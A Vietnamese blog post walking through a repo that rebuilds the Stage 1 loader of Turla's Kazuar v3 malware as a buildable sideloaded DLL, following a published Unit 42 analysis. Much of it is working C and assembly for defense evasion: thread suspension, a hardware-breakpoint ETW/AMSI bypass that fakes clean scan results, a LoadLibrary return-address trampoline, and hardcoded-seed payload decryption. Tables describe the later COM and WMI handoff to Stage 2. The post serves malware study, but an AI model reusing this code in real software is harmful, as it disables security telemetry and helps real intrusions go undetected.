---
layout: blog
title: "Kazuar v3 Evasion Technique"
description: "Phân tích toàn bộ Stage 1 của Turla Kazuar v3 Loader theo bài viết trên r136a1.dev và cấu trúc repo cài đặt: từ Thread Suspension, Patchless ETW/AMSI, LoadLibrary Control Flow Redirection đến chuỗi WMI, ADODB.Stream, ShellWindows và COM Surrogate handoff."
date: 2026-12-20
author: Kaiversus
difficulty: Intermediate
---

## Overview

Trong bài phân tích [COMmand & Evade: Turla's Kazuar v3 Loader](https://r136a1.dev/2026/01/14/command-and-evade-turlas-kazuar-v3-loader/) trên `r136a1.dev`, Dominik Reichel (Unit 42) đã chỉ ra một điểm rất đặc trưng của Kazuar v3: thay vì tự mình thực hiện các thao tác nhạy cảm trên Registry, Filesystem hay tạo `thread` mới, **Stage 1 (`hpbprndiLOC.dll`)** tận dụng tối đa cơ chế **Windows Loader** và **Component Object Model (COM)** để vừa vô hiệu hóa [[telemetry::dữ liệu giám sát hệ thống được ghi nhận bởi OS hoặc EDR]], vừa đẩy quyền thực thi hành vi sang các process hệ thống hợp pháp như `wmiprvse.exe`, `explorer.exe`, và `dllhost.exe`.

Repo này cài đặt trọn vẹn luồng Stage 1 của Kazuar v3 trong một DLL duy nhất (`build/hpbprndiLOC.dll`), kết hợp 3 [[POC::Proof of Concept, mã nguồn mẫu chứng minh tính khả thi của một kỹ thuật]] của tác giả (`PatchlessEtwAndAmsiBypass`, `LoadLibraryControlFlowRedirection`, `ShellWindowComFolderCreate`) cùng toàn bộ chuỗi thao tác COM/WMI/Crypto của Stage 1. Trong đó, 5 kỹ thuật evasion có thể bật/tắt độc lập qua `build.py`, còn 4 thao tác lõi của Stage 1 (`decrypt_payload`, `wmi_registry`, `adodb_stream`, `com_activate`) luôn được bật để chạy xuyên suốt từ lúc DLL được nạp đến điểm chuyển giao sang Stage 2.

<img src="/assets/images/blogs/kazuar/ref_file_execution_chain.png" alt="Kazuar v3 Overall File Execution Chain (r136a1.dev)" style="width: 100%;">

### Execution Context: Sideloading Chain & DllMain Loader Lock

Theo bài phân tích gốc, chuỗi lây nhiễm bắt đầu từ VBScript `8RWRLT.vbs` tải về `hpbprndi.exe` (một binary hợp pháp của HP dùng làm host process) cùng `hpbprndiLOC.dll` ([[MFC Satellite DLL::DLL chứa tài nguyên ngôn ngữ/giao diện của ứng dụng MFC, được nạp động qua LoadLibrary khi khởi chạy]] bị sideload) và các file payload mã hóa. Khi `hpbprndi.exe` gọi `LoadLibraryA("hpbprndiLOC.dll")`, Windows Loader gọi vào `DllMain(DLL_PROCESS_ATTACH)` trong khi đang giữ [[Loader Lock::critical section nội bộ (LdrpLoaderLock) của Windows dùng để đồng bộ hóa việc nạp/gỡ module trong một process]]. Hiểu đơn giản, `Loader Lock` là khóa độc quyền của Windows PE Loader dùng để bảo vệ danh sách module trong bộ nhớ không bị hai `thread` sửa đổi cùng lúc. Trong thời gian khóa này còn hiệu lực (tức toàn bộ thời gian `DllMain` đang chạy), bất kỳ lời gọi nào lại cần xin `Loader Lock` (như nạp thêm DLL, khởi tạo `COM` qua `CoCreateInstance`, tạo `thread` mới và chờ nó chạy) đều sẽ bị chặn đứng và gây ra [[deadlock::tình trạng hai hay nhiều thread chờ đợi lẫn nhau vô thời hạn]] hoặc [[race condition::lỗi tranh chấp xảy ra khi nhiều thread truy cập hoặc sửa đổi cùng một vùng dữ liệu không đồng bộ]].

Trong mẫu thật của Kazuar v3, `DllMain` điều phối 4 hàm export (`Fxmbrfqx`, `Qtupnngh`, `Iotnj`, `Waoqmz`) thông qua các [[callback API::các hàm Win32 nhận con trỏ hàm từ người gọi để hệ điều hành tự động gọi ngược lại khi duyệt tài nguyên]] lồng nhau (`EnumWindows`, `EnumSystemCodePagesW`, `EnumResourceTypesW`, `EnumDesktopsW`) để làm rối luồng thực thi.

<img src="/assets/images/blogs/kazuar/ref_native_loader_control_flow.png" alt="Native Loader Control Flow: DllMain to Exported Functions (r136a1.dev)" style="width: 75%;">

<img src="/assets/images/blogs/kazuar/img_01.png" alt="Kazuar v3 Stage 1: DllMain Execution Flow" style="width: 100%;">

Để xử lý ràng buộc này, `src/dllmain.c` tách quá trình thực thi thành hai pha nối tiếp nhau một cách tự nhiên. Ở **Pha 1 (khi vẫn còn nằm trong `DllMain` và đang giữ `Loader Lock`)**, loader chỉ làm những việc nhẹ nhàng và tối quan trọng để dọn đường: tạm dừng các `thread` khác nhằm tránh xung đột bộ nhớ, cài đặt cơ chế chặn ETW/AMSI qua `hardware breakpoint`, và gắn một đoạn chuyển hướng tạm thời ngay tại `return address` của `LoadLibrary`. Sau khi hoàn tất, `DllMain` đánh thức các `thread` khác rồi trả về `TRUE` như một DLL hoàn toàn bình thường. Ngay khoảnh khắc `LoadLibrary` nhả `Loader Lock` và chuẩn bị quay về `hpbprndi.exe`, **Pha 2** mới thực sự bắt đầu: luồng CPU bị bẻ hướng sang `target.asm`, lập tức gỡ bỏ đoạn chuyển hướng để xóa dấu vết, rồi mới gọi `ExecuteStage1Payload()` thực thi toàn bộ chuỗi giải mã và COM Abuse ở trạng thái tự do.

---

## Stage 1 Repository Architecture

Bảng dưới đây đối chiếu trực tiếp giữa các hàm/giai đoạn trong bài phân tích gốc trên `r136a1.dev` với từng file nguồn trong repo:

| Nhóm | Thành phần gốc (Blog `r136a1.dev`) | File trong repo | Vai trò chính |
| --- | --- | --- | --- |
| **Builder** | Toolchain cấu hình mẫu | `build.py` | Sinh `src/config.h` (`CORE_FEATURES` luôn bật + `EVASION_FEATURES` theo CLI) và compile 10 file C + `src/poc/target.asm` thành `hpbprndiLOC.dll`. |
| **Orchestrator** | `DllMain` | `src/dllmain.c` | Điều phối Step 1..3, 10 trong `DllMain` và hàm `ExecuteStage1Payload()` (Step 4..9) sau khi thoát `Loader Lock`. |
| **Evasion (Toggle)** | `Fxmbrfqx` (Thread Freeze) | `src/poc/thread_suspend.c` | Chụp snapshot và đóng băng mọi `thread` khác cùng `PID` để tránh `race condition` khi sửa `DrX` và ghi hook. |
| **Evasion (Toggle)** | `Qtupnngh` run 2 (HW BP) | `src/poc/evasion_etw_amsi.c` | POC #1: `VEH` + `Dr0`/`Dr1`/`Dr7` + `NtContinue` chặn `NtTraceControl` (ETW) và `AmsiScanBuffer` (AMSI). |
| **Evasion (Toggle)** | `Qtupnngh` run 1 + `Iotnj` + `Waoqmz` | `src/poc/control_flow.c` & `src/poc/target.asm` | POC #2: `StackWalk64` tìm `return address` của `LoadLibrary*`, ghi `trampoline` 13 bytes và tự gỡ khi kích hoạt. |
| **Core + Toggle** | Shell COM Folder Creation | `src/poc/com_folder.c` | POC #3: Dùng `CLSID_ShellWindows` nhờ `explorer.exe` tạo thư mục `C:\ProgramData\WindowsSupport\Packages\Drivers`. |
| **Core (Always)** | Stage 2 Assembly Decryption | `src/decrypt_payload.c` | Dùng Windows CNG (`bcrypt.h`) giải mã AES-256-CBC với Key = `SHA256(seed)` và IV = `MD5(seed)`. |
| **Core (Always)** | WMI `StdRegProv` (64-bit) | `src/wmi_registry.c` | Nhờ `wmiprvse.exe` sao chép `ADODB.Stream` vào `HKCU` và đăng ký 3 COM `CLSID` trỏ tới `mscoree.dll`. |
| **Core (Always)** | `ADODB.Stream` File Write | `src/adodb_stream.c` | Ghi payload `jtjdypzmb.yqg` xuống đĩa qua COM `ADODB.Stream` thay vì gọi `CreateFileW`/`WriteFile`. |
| **Core (Always)** | COM Surrogate Handoff | `src/com_activate.c` | Gọi `CoCreateInstance` kích hoạt 3 `CLSID` để `mscoree.dll` nạp CLR vào `dllhost.exe` (điểm chuyển giao Stage 2). |

Để thấy cách các module trên ghép lại thành một pipeline hoàn chỉnh, `src/dllmain.c` đóng vai trò bộ điều phối trung tâm: `DllMain` chỉ lo thiết lập các cơ chế evasion rồi trả về, còn toàn bộ chuỗi giải mã và COM Abuse được dời sang `ExecuteStage1Payload()` để chạy sau khi `LoadLibrary` đã nhả `Loader Lock`.

```c
// src/dllmain.c: Điều phối toàn bộ Stage 1 qua hai pha tách biệt
BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved) {
    if (fdwReason != DLL_PROCESS_ATTACH) return TRUE;

    SuspendOtherThreads();                    // Step 1: Đóng băng các thread khác
    SetupPatchlessBypass(bEtw, bAmsi);        // Step 2: Gắn HW BP cho ETW/AMSI

    // Step 3: Tìm return address của LoadLibrary* và gắn 13B trampoline
    TargetFunction();
    g_pTargetAddress = (UINT_PTR)SearchTargetAddress((LPCVOID)g_pNearTargetAddress);
    g_pReturnLoadLibrary = GetLoadLibraryReturnAddress();
    g_lpSavedBytes = SaveOriginalBytes((LPCVOID)g_pReturnLoadLibrary, 13);
    HookAtAddress((LPVOID)g_pReturnLoadLibrary, (LPVOID)g_pTargetAddress);

done:
    ResumeOtherThreads();                     // Step 10: Mở lại các thread trước khi thoát DllMain
    return TRUE;
}

// Được gọi từ target.asm sau khi LoadLibrary RET và đã gỡ hook
void ExecuteStage1Payload(void) {
    DecryptPayloadFile(wszPath, &pDecrypted, &cbDecrypted); // Step 4: Giải mã Stage 2
    CopyADODBStreamRegistration();                          // Step 5: Nhân bản ADODB.Stream vào HKCU
    CreateFolderViaCOM(L"C:\\ProgramData", ...);            // Step 6: Tạo folder qua explorer.exe
    WriteFileViaADODB(PAYLOAD_PATH, ...);                   // Step 7: Ghi file qua ADODB.Stream
    RegisterCOMClass(L"{D6BCEDD7-...}", PAYLOAD_PATH);      // Step 8: Đăng ký 3 CLSID qua WMI
    ActivateCOMClasses();                                   // Step 9: Kích hoạt Stage 2 (dllhost.exe)
}
```

**Code Flow Summary (`src/dllmain.c`):** Tách biệt rạch ròi giữa pha chuẩn bị (nằm trong `DllMain` khi đang giữ `Loader Lock`) và pha thực thi COM (`ExecuteStage1Payload`, chỉ chạy sau khi `LoadLibrary` quay về `target.asm`), giúp tránh `deadlock` mà không cần tạo `thread` mới.

---

## Author's POCs Overview

Trước khi đi vào từng bước thực thi của Stage 1, cần nắm rõ 3 [[POC::Proof of Concept, mã nguồn mẫu chứng minh tính khả thi của một kỹ thuật]] do tác giả bài phân tích (TheEnergyStory / Dominik Reichel) công bố riêng lẻ để tái hiện các kỹ thuật cốt lõi của Kazuar v3:

1. `PatchlessEtwAndAmsiBypass` ([GitHub](https://github.com/TheEnergyStory/PatchlessEtwAndAmsiBypass)): Giải quyết bài toán vô hiệu hóa [[ETW::Event Tracing for Windows, hệ thống ghi nhật ký sự kiện nhân và user-mode của Windows]] và [[AMSI::Antimalware Scan Interface, giao diện chuẩn cho phép ứng dụng gửi buffer/script cho phần mềm bảo mật quét]] mà không ghi đè byte nào lên bộ nhớ `.text` của `ntdll.dll` hay `amsi.dll`. POC này dùng `Hardware Breakpoint` (`Dr0`/`Dr1`/`Dr7`) kết hợp `Vectored Exception Handler (VEH)` và `NtContinue` để chặn đứng `NtTraceControl` cùng `AmsiScanBuffer` ở tầng CPU (tương ứng **Step 2**).
    
2. `LoadLibraryControlFlowRedirection` ([GitHub](https://github.com/TheEnergyStory/LoadLibraryControlFlowRedirection)): Giải quyết bài toán thoát khỏi `Loader Lock` của `DllMain` mà không cần gọi `CreateThread` hay `QueueUserAPC`. POC này dùng `StackWalk64` lần ngược call stack để tìm `return address` của `LoadLibrary*`, gắn tạm một đoạn `trampoline` 13 bytes để chuyển hướng luồng chạy sau khi `LoadLibrary` nhả `Loader Lock`, rồi gỡ bỏ hook ngay lập tức (tương ứng **Step 3**).
    
3. `ShellWindowComFolderCreate` ([GitHub](https://github.com/TheEnergyStory/ShellWindowComFolderCreate)): Giải quyết bài toán [[process attribution::việc hệ điều hành/EDR gắn nhãn nguồn gốc hành động cho một process cụ thể]] khi tạo thư mục staging trên đĩa. Thay vì để `hpbprndi.exe` gọi `CreateDirectoryW`, POC này đi qua chuỗi `IDispatch` của `CLSID_ShellWindows` để yêu cầu `explorer.exe` tự tạo thư mục thông qua `LRPC` (tương ứng **Step 6**).
    

---

## Stage 1 Mechanisms (10-Step Flow)

Tổng hợp từ chuỗi sideloading đến khi chuyển giao sang Stage 2, toàn bộ Stage 1 vận hành theo đúng trình tự 10 bước sau:

| Step | Tên bước | Process thực thi | Mục tiêu chính |
| --- | --- | --- | --- |
| **1** | **Suspend threads** | `hpbprndi.exe` | Đóng băng toàn bộ `thread` khác để tránh `race condition`. |
| **2** | **ETW/AMSI bypass** | Trong `process` | Tắt logging ETW và scanning AMSI bằng `Dr0`/`Dr1` + `VEH`. |
| **3** | **Control Flow Redirection** | Trong `process` | Hook `LoadLibrary` return address để thoát khỏi `Loader Lock`. |
| **4** | **Decrypt payload** | Trong `process` | Giải mã `.NET` assembly (`jtjdypzmb.yqg`) trong memory bằng AES-256-CBC. |
| **5** | **WMI Registry** | `wmiprvse.exe` | Sao chép đăng ký `ADODB.Stream` vào `HKCU` bằng `StdRegProv`. |
| **6** | **Shell COM Folder** | `explorer.exe` | Tạo thư mục `C:\ProgramData\WindowsSupport\Packages\Drivers`. |
| **7** | **ADODB.Stream** | Trong `process` | Ghi file `.NET` assembly xuống đĩa qua COM thay cho `CreateFileW`. |
| **8** | **WMI Registry (lần 2)** | `wmiprvse.exe` | Đăng ký 3 COM `CLSID` trỏ tới `mscoree.dll` và `jtjdypzmb.yqg`. |
| **9** | **CoCreateInstance** | `dllhost.exe` | Kích hoạt COM surrogate nạp CLR chạy Stage 2. |
| **10** | **Resume threads** | `hpbprndi.exe` | Mở đóng băng các `thread` còn lại, `hpbprndi.exe` tiếp tục bình thường. |

### Step 1: Suspend Threads (`Fxmbrfqx` -> `src/poc/thread_suspend.c`)

Trong một `process` Windows, hiếm khi chỉ có một `thread` chạy đơn lẻ; các thư viện hệ thống hoặc agent giám sát luôn có thể chạy song song trên những `thread` khác trong cùng `address space`. Nếu loader đang sửa thanh ghi debug hoặc ghi đè `trampoline` lên vùng nhớ thực thi mà một `thread` khác vô tình chạy ngang qua đúng địa chỉ đó, `process` sẽ lập tức crash vì `ACCESS_VIOLATION`. Đó là lý do ở bước đầu tiên, loader phải đóng băng toàn bộ các `thread` còn lại trước khi thực hiện bất kỳ thao tác nhạy cảm nào.

```c
// src/poc/thread_suspend.c: Đóng băng các thread khác cùng process để tránh race condition
BOOL SuspendOtherThreads() {
    DWORD dwPid = GetCurrentProcessId();
    DWORD dwTid = GetCurrentThreadId();
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (hSnap == INVALID_HANDLE_VALUE) return FALSE;

    THREADENTRY32 te = { .dwSize = sizeof(THREADENTRY32) };
    if (Thread32First(hSnap, &te)) {
        do {
            if (te.th32OwnerProcessID == dwPid && te.th32ThreadID != dwTid) {
                HANDLE hThread = OpenThread(THREAD_SUSPEND_RESUME, FALSE, te.th32ThreadID);
                if (hThread) {
                    SuspendThread(hThread);
                    CloseHandle(hThread);
                }
            }
        } while (Thread32Next(hSnap, &te));
    }
    CloseHandle(hSnap);
    return TRUE;
}
```

**Code Breakdown (`src/poc/thread_suspend.c`):**
* **Block 1 (Snapshot & Filter)**: Windows không có API chụp danh sách thread riêng cho một `process`, nên code phải quét toàn hệ thống rồi tự lọc đúng các `thread` thuộc `hpbprndi.exe` và loại trừ chính `thread` hiện tại để không tự treo mình.
* **Block 2 (Stateless Suspend & Close)**: Sau khi gọi `SuspendThread`, `handle` được đóng ngay thay vì phải giữ mảng toàn cục; đến cuối `DllMain`, `ResumeOtherThreads()` sẽ chụp lại snapshot tương tự để đánh thức mọi `thread` còn lại.
    

### Step 2: Patchless ETW & AMSI Bypass (`src/poc/evasion_etw_amsi.c`)

Tại sao Kazuar v3 lại cần vô hiệu hóa ETW và AMSI ngay ở Stage 1? Bởi vì ở các bước sau, Stage 1 sẽ thao tác liên tục với WMI, `ADODB.Stream`, và cuối cùng là nạp một `.NET Assembly` (`jtjdypzmb.yqg`) vào CLR. Cả CLR (từ .NET 4.8 trở đi) lẫn nhiều sensor của EDR đều gửi sự kiện qua [[ETW::Event Tracing for Windows, hệ thống ghi nhật ký sự kiện nhân và user-mode của Windows]] và gửi buffer assembly qua [[AMSI::Antimalware Scan Interface, giao diện chuẩn cho phép ứng dụng gửi buffer/script cho phần mềm bảo mật quét]].

<img src="/assets/images/blogs/kazuar/img_02.png" alt="Patchless ETW &amp; AMSI Bypass via Hardware Breakpoints" style="width: 100%;">

Cách truyền thống để vô hiệu hóa ETW và AMSI là mở quyền ghi lên vùng nhớ code của `ntdll.dll` và `amsi.dll`, rồi chép đè lệnh `RET` vào đầu hàm kiểm tra. Nhược điểm lớn của cách này là làm thay đổi mã máy gốc trên RAM, rất dễ bị các cơ chế kiểm tra toàn vẹn bộ nhớ phát hiện. Thay vào đó, Kazuar v3 chọn hướng **patchless**: không sửa bất kỳ byte nào của DLL hệ thống, mà nhờ chính phần cứng CPU theo dõi giúp.

Trên CPU x64 có sẵn các thanh ghi debug (`Dr0`..`Dr3` lưu địa chỉ cần canh, `Dr7` dùng để bật/tắt). Khi gắn địa chỉ của hàm ghi log ETW (`NtTraceControl`) và hàm quét AMSI (`AmsiScanBuffer`) vào hai thanh ghi này, CPU sẽ tự động dừng lại và phát ra một ngoại lệ phần cứng ngay trước khi hàm kịp chạy. Lúc này, một `exception handler` cấp process ([[VEH::Vectored Exception Handler, cơ chế xử lý ngoại lệ cấp process chạy trước SEH]], ưu tiên cao hơn [[SEH::Structured Exception Handler, cơ chế xử lý ngoại lệ gắn theo từng thread/stack frame]]) sẽ đón lấy quyền điều khiển, giả vờ rằng hàm đã chạy xong và trả về kết quả an toàn cho caller. Điểm tinh tế là thay vì dùng API quen thuộc dễ bị EDR soi (`SetThreadContext`), loader gọi thẳng `NtContinue` để áp dụng ngay bộ thanh ghi debug mới vào CPU.

<img src="/assets/images/blogs/kazuar/img_06.png" alt="x64 Stack &amp; Debug Registers: Patchless ETW/AMSI Spoofing" style="width: 100%;">

```c
// src/poc/evasion_etw_amsi.c: VehHandler xử lý ngoại lệ EXCEPTION_SINGLE_STEP từ Dr0/Dr1
static ULONG VehHandler(PEXCEPTION_POINTERS pExInfo) {
    if (pExInfo->ExceptionRecord->ExceptionCode != EXCEPTION_SINGLE_STEP)
        return EXCEPTION_CONTINUE_SEARCH;

    PVOID addr = pExInfo->ExceptionRecord->ExceptionAddress;
    PCONTEXT ctx = pExInfo->ContextRecord;

    if (addr == g_pNtTraceControl) {
        // ETW: Pop return address từ đỉnh stack rồi nhảy thẳng về caller
        ctx->Rip = *(ULONG_PTR*)ctx->Rsp;
        ctx->Rsp += 8;
        return EXCEPTION_CONTINUE_EXECUTION;
    }

    if (addr == g_pAmsiScanBuffer) {
        // AMSI: Tham số thứ 6 (AMSI_RESULT* pResult) nằm tại [RSP + 48] trên x64
        PULONG pResult = *(PULONG*)(ctx->Rsp + 48);
        *pResult = 0; // AMSI_RESULT_CLEAN
        ctx->Rip = *(ULONG_PTR*)ctx->Rsp;
        ctx->Rsp += 8;
        ctx->Rax = S_OK;
        return EXCEPTION_CONTINUE_EXECUTION;
    }
    return EXCEPTION_CONTINUE_SEARCH;
}

// Thiết lập Dr0/Dr1/Dr7 và nạp ngay vào CPU bằng NtContinue
AddVectoredExceptionHandler(1, (PVECTORED_EXCEPTION_HANDLER)VehHandler);
CONTEXT ctx = { .ContextFlags = CONTEXT_DEBUG_REGISTERS };
GetThreadContext(GetCurrentThread(), &ctx);

ctx.Dr0 = (ULONG_PTR)g_pNtTraceControl;  ctx.Dr7 |= 0x1; // Local enable Dr0
ctx.Dr1 = (ULONG_PTR)g_pAmsiScanBuffer; ctx.Dr7 |= 0x4; // Local enable Dr1

PFN_NtContinue pfnNtContinue = (PFN_NtContinue)GetProcAddress(hNtDll, "NtContinue");
pfnNtContinue(&ctx, FALSE); // Áp dụng CONTEXT ngay lập tức không qua SetThreadContext
```

**Code Flow Summary (`src/poc/evasion_etw_amsi.c`):** (1) Đăng ký `exception handler` và nạp địa chỉ mục tiêu vào debug register -> (2) Khi CPU chạm breakpoint, tự giả lập kết quả trả về sạch mà không chạy hàm gốc.

- **Block 1 (Setup Debug Registers)**: Đăng ký `VehHandler` ở vị trí ưu tiên đầu tiên, gán hai địa chỉ mục tiêu vào `Dr0`/`Dr1` rồi dùng `NtContinue` ép CPU nạp ngay trạng thái mới mà không cần đi qua `SetThreadContext`.
- **Block 2 (Spoof Return inside `VehHandler`)**: Khi ngoại lệ `EXCEPTION_SINGLE_STEP` nổ ra, handler lấy `return address` từ đỉnh [[stack::vùng nhớ ngăn xếp lưu trữ return address và tham số truyền vào hàm]] gán lại cho `RIP` và dọn `RSP` giống hệt lệnh `RET`. Riêng với `AmsiScanBuffer`, vì tham số thứ 6 chứa kết quả quét nằm sau [[shadow space::vùng 32 bytes trống trên stack mà caller phải cấp phát trước khi gọi hàm theo quy ước x64 fastcall]] ở offset `+48`, handler ghi đè giá trị sạch (`AMSI_RESULT_CLEAN`) vào đó trước khi trả về `S_OK`.
    

### Step 3: LoadLibrary Control Flow Redirection (`Qtupnngh` -> `src/poc/control_flow.c` + `src/poc/target.asm`)

Bài toán hóc búa nhất của Stage 1 là làm sao chạy toàn bộ payload **sau khi `DllMain` đã thoát** (tức `Loader Lock` đã được giải phóng) mà **không phải gọi `CreateThread` hay `QueueUserAPC`** vốn rất dễ bị EDR đánh dấu. Trong mẫu gốc, hàm `Qtupnngh` được gọi hai lần cùng `Iotnj` và `Waoqmz` để giải quyết bài toán này bằng cách mượn chính `return address` của `LoadLibrary()`.

Ở **Pha A (khi còn trong `DllMain`)**, loader đi ngược lên `call stack` để tìm xem `hpbprndi.exe` đang đứng chờ ở đâu ngay sau lệnh gọi `LoadLibrary()`. Sau khi tìm được `return address` đó và sao lưu lại 13 bytes gốc, nó ghi đè một `trampoline` trỏ về vùng code Assembly đích (`target.asm`). Đến **Pha B (ngay khi `DllMain` trả về `TRUE`)**, Windows Loader nhả `Loader Lock` và thực hiện lệnh `RET` cuối cùng của `LoadLibrary()`. Thay vì tiếp tục chạy bình thường trong `hpbprndi.exe`, CPU chạy trúng đoạn `trampoline` và rẽ vào `target.asm`. Việc đầu tiên `target.asm` làm là ghi trả 13 bytes gốc để xóa sạch dấu vết hook khỏi RAM, chạy toàn bộ chuỗi Stage 1 bên ngoài `Loader Lock`, rồi mới khôi phục stack để trả `hpbprndi.exe` về đúng dòng lệnh ban đầu.

<img src="/assets/images/blogs/kazuar/img_07.png" alt="Memory &amp; Stack Layout: 13-Byte Trampoline &amp; Clean Return" style="width: 100%;">

```c
// src/poc/control_flow.c: Quét signature 0x50 0x56, stack walk và ghi/gỡ 13B trampoline
LPVOID SearchTargetAddress(LPCVOID lpStart) {
    BYTE buf[32];
    if (memcpy_s(buf, sizeof(buf), lpStart, sizeof(buf)) != 0) return NULL;
    UINT_PTR addr = (UINT_PTR)lpStart;
    for (SIZE_T i = 0; i < sizeof(buf); i++) {
        if (buf[i] == 0x50 && i + 1 < sizeof(buf) && buf[i + 1] == 0x56)
            return (LPVOID)addr; // Tìm thấy PUSH RAX; PUSH RSI
        addr++;
    }
    return NULL;
}

// StackWalk64 tìm return address của LoadLibraryA/W/ExA/ExW
while (TRUE) {
    BOOL ok = StackWalk64(IMAGE_FILE_MACHINE_AMD64, hProcess, hThread, &sf, &context,
                          NULL, (void*)funcs.pSymFunctionTableAccess64,
                          (void*)funcs.pSymGetModuleBase64, NULL);
    if (sf.AddrPC.Offset == 0) break;
    if (SymFromAddr(hProcess, sf.AddrPC.Offset, &disp, pSym)) {
        if (strcmp(pSym->Name, szLoadLibraries[i]) == 0) {
            result = sf.AddrReturn.Offset; // Return address nằm trong caller
            break;
        }
    }
}

// Ghi 13 bytes trampoline tại g_pReturnLoadLibrary: MOV R10, target; CALL R10
VirtualProtect(lpPatch, 13, PAGE_EXECUTE_READWRITE, &dwOld);
*(WORD*)((UINT_PTR)lpPatch) = 0xBA49;                      // MOV R10, imm64
*(UINT_PTR*)((UINT_PTR)lpPatch + 2) = (UINT_PTR)g_pTargetAddress;
*(BYTE*)((UINT_PTR)lpPatch + 10) = 0x41;                   // CALL R10
*(BYTE*)((UINT_PTR)lpPatch + 11) = 0xFF;
*(BYTE*)((UINT_PTR)lpPatch + 12) = 0xD2;
VirtualProtect(lpPatch, 13, dwOld, &dwDummy);
```

```asm
; src/poc/target.asm: Hai pha thực thi trong TargetFunction
TargetFunction PROC
    push rbp
    mov rbp, rsp
    sub rsp, 20h
    mov rax, g_lpSavedBytes
    test rax, rax
    jz get_near_target_address
    mov rax, g_pReturnLoadLibrary
    test rax, rax
    jnz target_address
get_near_target_address:
    push rax
    call next_instr
next_instr:
    pop rax                        ; Lấy địa chỉ runtime trong .text làm mốc tìm 0x50 0x56
    mov g_pNearTargetAddress, rax
    pop rax
    jmp epilogue
target_address:
    push rax                       ; Opcode 0x50 (SearchTargetAddress quét tìm cặp byte này)
    push rsi                       ; Opcode 0x56
    sub rsp, 8
    push r8
    push r9
    sub rsp, 20h
    mov rdx, g_pReturnLoadLibrary
    mov rcx, g_lpSavedBytes
    mov r8d, 0Dh
    call UnhookAtAddress           ; Khôi phục ngay 13 bytes gốc
    call MainRedirectTargetFunction ; Chạy ExecuteStage1Payload() bên ngoài Loader Lock
    mov rax, g_pReturnLoadLibrary
    add rsp, 20h
    pop r9
    pop r8
    add rsp, 8
    pop rsi
    mov [rsp+8h], rax              ; Ghi đè return address trên stack để quay về caller
    pop rax
    ret
epilogue:
    add rsp, 20h
    pop rbp
    ret
TargetFunction ENDP
```

<img src="/assets/images/blogs/kazuar/img_03.png" alt="LoadLibrary Control Flow Redirection (control_flow.c + target.asm)" style="width: 100%;">

**Code Flow Summary (`src/poc/control_flow.c` + `src/poc/target.asm`):** (1) Tự định vị nhãn đích trong `.text` -> (2) Lần ngược call stack tìm chỗ `LoadLibrary` trả về và ghi 13-byte `trampoline` -> (3) Khi `LoadLibrary` thoát, tự gỡ hook, chạy Stage 1, rồi trả về đúng caller.

- **Block 1 (Locate Target under ASLR)**: Do địa chỉ nạp DLL thay đổi mỗi lần chạy vì ASLR, lần gọi đầu dùng mẹo `call/pop` để tự lấy địa chỉ runtime gần đích, rồi quét tìm cặp [[opcode::mã máy nhị phân tương ứng với từng lệnh CPU]] [[prologue::đoạn lệnh mở đầu của một hàm dùng để lưu trữ thanh ghi và thiết lập stack frame]] `0x50 0x56` đánh dấu `entry point` đích.
- **Block 2 (Stack Walk & 13-Byte Trampoline)**: `StackWalk64` lần ngược lên tới `LoadLibrary*` để lấy `return address`. Đoạn `trampoline` dùng scratch register `R10` (`MOV R10, imm64; CALL R10`) vì theo quy ước x64 Windows, `R10` không làm hỏng các thanh ghi chứa tham số hàm.
- **Block 3 (Unhook & Return Cleanly)**: Ngay khi `LoadLibrary` `RET` trúng hook, `target.asm` lập tức hoàn trả 13 bytes gốc để không lưu dấu vết trên RAM, chạy payload Stage 1, rồi ghi đè lại `return address` trên stack để `hpbprndi.exe` chạy tiếp bình thường.
    

---

<img src="/assets/images/blogs/kazuar/img_05.png" alt="Kazuar v3 Stage 1 Core Payload Chain (ExecuteStage1Payload)" style="width: 100%;">

### Step 4: Decrypt Payload in Memory (`src/decrypt_payload.c`)

Khi đã thoát khỏi `Loader Lock`, Stage 1 bắt đầu giải mã payload Stage 2 (`.NET` COM assembly `jtjdypzmb.yqg`) ngay trong memory. Thay vì mang theo thư viện mã hóa cồng kềnh như OpenSSL, code sử dụng trực tiếp bộ API mật mã có sẵn của Windows là **[[Windows CNG::Cryptography API Next Generation, bộ API mật mã chuẩn của Windows (bcrypt.dll) thay thế CryptoAPI cũ]]** (`bcrypt.h`), suy xuất khóa AES-256 và IV từ một chuỗi seed cố định (`"2337973361"`) rồi giải mã theo mode AES-256-CBC.
    

```c
// src/decrypt_payload.c: Suy xuất Key = SHA256(seed), IV = MD5(seed) và giải mã AES-256-CBC
BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_SHA256_ALGORITHM, NULL, 0);
BCryptCreateHash(hAlg, &hHash, NULL, 0, NULL, 0, 0);
BCryptHashData(hHash, (PUCHAR)seed, cbSeed, 0);
BCryptFinishHash(hHash, pKey, 32, 0); // 32-byte AES-256 key

BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_MD5_ALGORITHM, NULL, 0);
BCryptCreateHash(hAlg, &hHash, NULL, 0, NULL, 0, 0);
BCryptHashData(hHash, (PUCHAR)seed, cbSeed, 0);
BCryptFinishHash(hHash, pIV, 16, 0);  // 16-byte IV

// Giải mã AES-256-CBC 2 lượt bằng Windows CNG
BCryptOpenAlgorithmProvider(&hAes, BCRYPT_AES_ALGORITHM, NULL, 0);
BCryptSetProperty(hAes, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_CBC,
                  sizeof(BCRYPT_CHAIN_MODE_CBC), 0);
BCryptGenerateSymmetricKey(hAes, &hKey, NULL, 0, key, 32, 0);

// Lượt 1: truyền pbOutput = NULL để lấy kích thước plaintext cần cấp phát
memcpy(ivCopy, iv, 16);
BCryptDecrypt(hKey, pEncrypted, cbFile, NULL, ivCopy, 16, NULL, 0, &cbPlaintext, BCRYPT_BLOCK_PADDING);

// Lượt 2: reset ivCopy rồi giải mã thật vào vùng nhớ heap
*ppDecrypted = (BYTE*)HeapAlloc(GetProcessHeap(), 0, cbPlaintext);
memcpy(ivCopy, iv, 16);
BCryptDecrypt(hKey, pEncrypted, cbFile, NULL, ivCopy, 16, *ppDecrypted,
              cbPlaintext, pcbDecrypted, BCRYPT_BLOCK_PADDING);
```

**Code Flow Summary (`src/decrypt_payload.c`):** (1) Băm seed tạo Key & IV -> (2) Giải mã AES-256-CBC hai lượt qua Windows CNG.

